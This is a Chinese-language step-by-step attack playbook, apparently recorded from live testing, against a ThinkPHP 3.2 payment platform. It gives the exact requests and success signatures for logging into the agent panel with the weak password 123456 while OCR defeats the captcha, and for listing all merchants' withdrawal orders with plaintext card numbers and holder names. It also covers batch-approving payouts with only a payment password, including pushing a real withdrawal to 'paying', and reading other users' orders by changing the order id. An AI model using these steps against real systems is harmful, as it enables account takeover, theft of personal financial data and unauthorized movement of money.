# 代理面板弱凭据 + 代付批量审批 + 提款单全局可见 + 订单 IDOR（ThinkPHP 3.2 四方支付）

## 前置条件
- 商户弱凭据已确认（同源账号，代理表按用户名查询，非商户号）；本例 shanghu/123456，其支付密码同为 123456。
- 验证码 OCR：注意 agent 登录表单的验证码字段名实为 `captcha`（早期记为 varification 的口子是 user 侧登录；agent 侧提交错字段名会报「用户名、密码、验证码不能为空」）。agent 侧验证码字符集含中文/可达 5 位，ddddocr 单引擎易误读，建议多 OCR 引擎双读校验或人工复核，登录失败 6 次多为验证码误读而非凭据失效。
- 执行机可出网；有系统代理时 Python requests/curl 注意代理配置（本例经 127.0.0.1:7890）。

## ① 代理面板登录
```
GET  /agent_Login_index.html                # 取 __hash__ 与 PHPSESSID
GET  /agent_Login_verifycode.html           # 取验证码图（同会话）
POST /Agent_Login_checklogin.html
     body: username=shanghu&<REDACTED>23456&captcha=<ocr>&__hash__=<页内hash>
     带 X-Requested-With: XMLHttpRequest
判据: 200 {"info":"登录成功","status":1,"url":"/agent_Index_index.html"}
对照: 用户名不存在 → {"info":"商户不存在！","status":...}
      缺任一字段/字段名错误 → "用户名、密码、验证码不能为空！"
```
登录后落 agent_Index_index.html；菜单含 agent_Withdrawal_{check,clearing,dfapply,index,payment}、agent_Account_{authorized,reconciliation,...}。

## ② 提款单列表全局可见（无归属过滤）
```
GET /agent_Withdrawal_index.html   （带 agent PHPSESSID）
```
判据：200 列表回显本商户之外的全部提款单（实测回显 w_id=1..4，商户编号全部为 10001）：w_id=1 为历史遗留单已「已打款」；w_id=2/3/4 为新建 100 元 T+0「未处理」，且卡号/开户名列明文回显（如 <REDACTED> | 虎子）。可直接锁定待推进的提款单 id。

## ③ 代付批量审批杠杆（仅支付密码，无二次鉴权）
```
GET  /agent_Withdrawal_check.html                       # 列商户代付申请
GET  /User_Withdrawal_dfPassBatch.html?id=<ids>         # 表单页（hidden id + password + __hash__）
POST /agent_Withdrawal_dfPassBatch.html
     body: id=<ids>&password=<支付密码>&__hash__=<表单页>
```
判据（口令校验与审核逻辑可区分）：
- password 错 → {"status":0,"msg":"支付密码有误!"}
- password 对、id 不存在/状态不满足 → {"status":0,"msg":"审核失败!"}（UPDATE 影响 0 行）
- password 对、id 为真实待审单（如 w_id=3 100 元 T+0 未处理）→ 进入批量通过流程，状态可推到打款中/已通过（dfRejectBatch 同构为驳回）。自审闭环：GET id=3 取表单 → POST 推打款中 → 轮询 /agent_Withdrawal_index.html 看状态变更。本口未见归属过滤证据（id=999999 回「审核失败」而非「无权限」）。

## ④ 订单详情 IDOR（换 oid 读全平台订单）
```
GET /agent_Order_show_oid_<id>.html   （带 agent PHPSESSID）
```
判据：200 回显订单详情（交易金额 / 提交时间 / 状态 / 通道 / notify 回调地址）。本商户订单索引仅 63-77，换 oid=1/10/30/50 全部回显他人订单。

## 常见失败原因
- 验证码识别失败：agent 侧字段名是 `captcha`；字符集含中文/5 位，换会话重取并用多 OCR 引擎交叉确认，连续失败先怀疑误读而非封号。
- __hash__ 过期/不匹配：ThinkPHP 表单令牌，每次 POST 前从对应页面重新提取。
- 批量审批返回「审核失败！」但口令正确：id 不存在或单据状态不满足 UPDATE 条件，不是口令错。
- 「商户不存在！」：代理表按用户名查询，用商户号会失败，改用用户名。